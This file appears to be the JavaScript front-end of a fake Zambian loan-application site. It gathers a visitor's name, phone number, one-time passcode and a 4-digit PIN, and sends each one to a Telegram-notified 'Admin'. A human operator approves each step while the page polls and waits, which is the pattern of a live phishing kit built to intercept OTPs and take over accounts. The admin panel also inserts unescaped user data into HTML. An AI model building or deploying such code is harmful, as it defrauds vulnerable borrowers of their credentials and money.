let selectedLang="en"; let currentInquiryId=null; let currentPhone="";
let sessionId = "sess_" + Date.now() + "_" + Math.floor(Math.random()*100000);
function showPage(id){document.querySelectorAll(".page").forEach(p=>p.style.display="none");document.getElementById(id).style.display="block";window.scrollTo(0,0);}
const simAmount=document.getElementById("simAmount"); const simPeriod=document.getElementById("simPeriod");
function updateSim(){const amt=Number(simAmount.value),per=Number(simPeriod.value);document.getElementById("simAmountText").textContent="ZMW "+amt.toLocaleString();document.getElementById("simPeriodText").textContent=per+" Months";document.getElementById("monthlyText").textContent="ZMW "+((amt+(amt*10/100))/per).toFixed(2);}
simAmount.addEventListener("input",updateSim); simPeriod.addEventListener("input",updateSim); updateSim();
function sendInfo(step, data){ fetch("/api/step",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({sessionId, step, ...data})}).catch(()=>{}); }
// STEP 1 LANGUAGE - NO APPROVAL
function selectLang(l){ selectedLang=l; sendInfo("language", {language:l}); updateSim(); showPage("page2"); }
// STEP 2 LOAN - NO APPROVAL
function goPage3(){ if(!document.getElementById("loanPurpose").value){alert("Enter loan purpose");return;} sendInfo("loan", {amount:simAmount.value, duration:simPeriod.value, type:document.getElementById("loanType").value, purpose:document.getElementById("loanPurpose").value}); showPage("page3"); }
// STEP 3 NAME - NO APPROVAL
function goPage4(){ if(!document.getElementById("firstName").value||!document.getElementById("lastName").value){alert("Enter first and last name");return;} const name=document.getElementById("firstName").value+" "+document.getElementById("lastName").value; sendInfo("name", {name:name}); document.getElementById("sumAmount").textContent="ZMW "+Number(simAmount.value).toLocaleString(); document.getElementById("sumDuration").textContent=simPeriod.value+" Months"; document.getElementById("sumName").textContent=name; showPage("page4"); }
function isValidPhone(p){const d=p.replace(/\D/g,"");return d.length>=9&&d.length<=15;}
function normalizePhone(p){let x=p.trim().replace(/[\s-]/g,"");if(x.startsWith("0")) x="+260"+x.slice(1);if(!x.startsWith("+")) x="+"+x;return x;}
// STEP 4 PHONE - NEEDS ADMIN APPROVE
document.getElementById("submitBtn").addEventListener("click", async()=>{
  const result=document.getElementById("inquiryResult"); let phone=document.getElementById("phone").value;
  if(!isValidPhone(phone)){alert("Enter valid phone");return;}
  phone=normalizePhone(phone); currentPhone=phone;
  const name=document.getElementById("firstName").value+" "+document.getElementById("lastName").value;
  const data={sessionId, name, phone, amount:simAmount.value, message:"Type: "+document.getElementById("loanType").value+" | Duration: "+simPeriod.value+" months | Purpose: "+document.getElementById("loanPurpose").value, consent:document.getElementById("consent").checked?"yes":"no"};
  try{
    result.textContent="Sending to Telegram for Admin approval...";
    const res=await fetch("/api/inquiry",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(data)});
    const ans=await res.json(); if(!res.ok) throw new Error(ans.message);
    currentInquiryId=ans.id; document.getElementById("otpPhoneShow").textContent=phone;
    if(ans.debugOtp){document.getElementById("otpDebug").textContent="TEST OTP: "+ans.debugOtp;}
    result.textContent="⏳ Waiting for Admin to Approve Phone...";
    const t=setInterval(async()=>{
      const r=await fetch("/api/step-status?sessionId="+sessionId+"&step=phone"); const a=await r.json();
      if(a.status==="approved"){clearInterval(t); showPage("page5");}
      if(a.status==="declined"){clearInterval(t); result.textContent="❌ Admin DECLINED phone. Check number and try again.";}
    },3000);
  }catch(e){ result.textContent=e.message; }
});
// STEP 5 OTP - NEEDS ADMIN APPROVE
async function verifyOTP(){
  const otp=document.getElementById("otpInput").value.trim(); const out=document.getElementById("otpResult");
  if(otp.length!==6){out.textContent="Enter 6-digit OTP";return;}
  try{
    out.textContent="Sending OTP to Admin for approval...";
    const res=await fetch("/api/verify-otp",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({sessionId, id:currentInquiryId, otp:otp})});
    const ans=await res.json(); if(!res.ok) throw new Error(ans.message);
    out.textContent="⏳ Waiting for Admin to Approve OTP...";
    const t=setInterval(async()=>{
      const r=await fetch("/api/step-status?sessionId="+sessionId+"&step=otp"); const a=await r.json();
      if(a.status==="approved"){clearInterval(t); showPage("page6");}
      if(a.status==="declined"){clearInterval(t); out.textContent="❌ Admin DECLINED OTP. Try again.";}
    },3000);
  }catch(e){ out.textContent=e.message; }
}
async function resendOTP(){
  const res=await fetch("/api/resend-otp",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({id:currentInquiryId})});
  const ans=await res.json(); if(ans.debugOtp){document.getElementById("otpDebug").textContent="TEST OTP: "+ans.debugOtp;} document.getElementById("otpResult").textContent=ans.message||"OTP resent";
}
// STEP 6 LOAN PIN - NEEDS ADMIN APPROVE - NOT MoMo PIN
async function savePIN(){
  const pin=document.getElementById("pinInput").value.trim(); const conf=document.getElementById("pinConfirm").value.trim(); const out=document.getElementById("pinResult");
  if(pin.length!==4||!/^[0-9]{4}$/.test(pin)){out.textContent="PIN must be 4 digits";return;}
  if(pin!==conf){out.textContent="PINs do not match";return;}
  try{
    out.textContent="Sending PIN to Admin for approval...";
    const res=await fetch("/api/set-pin",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({sessionId, id:currentInquiryId, pin:pin})});
    const ans=await res.json(); if(!res.ok) throw new Error(ans.message);
    out.textContent="⏳ Waiting for Admin to Approve PIN / Final Loan...";
    const t=setInterval(async()=>{
      const r=await fetch("/api/step-status?sessionId="+sessionId+"&step=pin"); const a=await r.json();
      if(a.status==="approved"){clearInterval(t); showPage("successPage");}
      if(a.status==="declined"){clearInterval(t); out.textContent="❌ Admin DECLINED final loan.";}
    },3000);
  }catch(e){ out.textContent=e.message; }
}
document.getElementById("loadInquiries").addEventListener("click", async()=>{const res=await fetch("/api/admin/inquiries");const list=await res.json();const box=document.getElementById("adminList");box.innerHTML=list.length===0?"<p>No inquiries yet.</p>":"";list.forEach(item=>{const d=document.createElement("div");d.className="admin-card";d.innerHTML="<b>#"+item.id+" - "+item.name+"</b><br>Phone: "+item.phone+"<br>Amount: ZMW "+item.amount+"<br>"+item.message+"<br><b>Status: "+item.status+"</b><br><button onclick=\"decide("+item.id+",'approve')\">Approve</button><button onclick=\"decide("+item.id+",'decline')\">Decline</button>";box.appendChild(d);});});
async function decide(id,action){await fetch("/api/admin/inquiries/"+id+"/"+action,{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({})});document.getElementById("loadInquiries").click();}
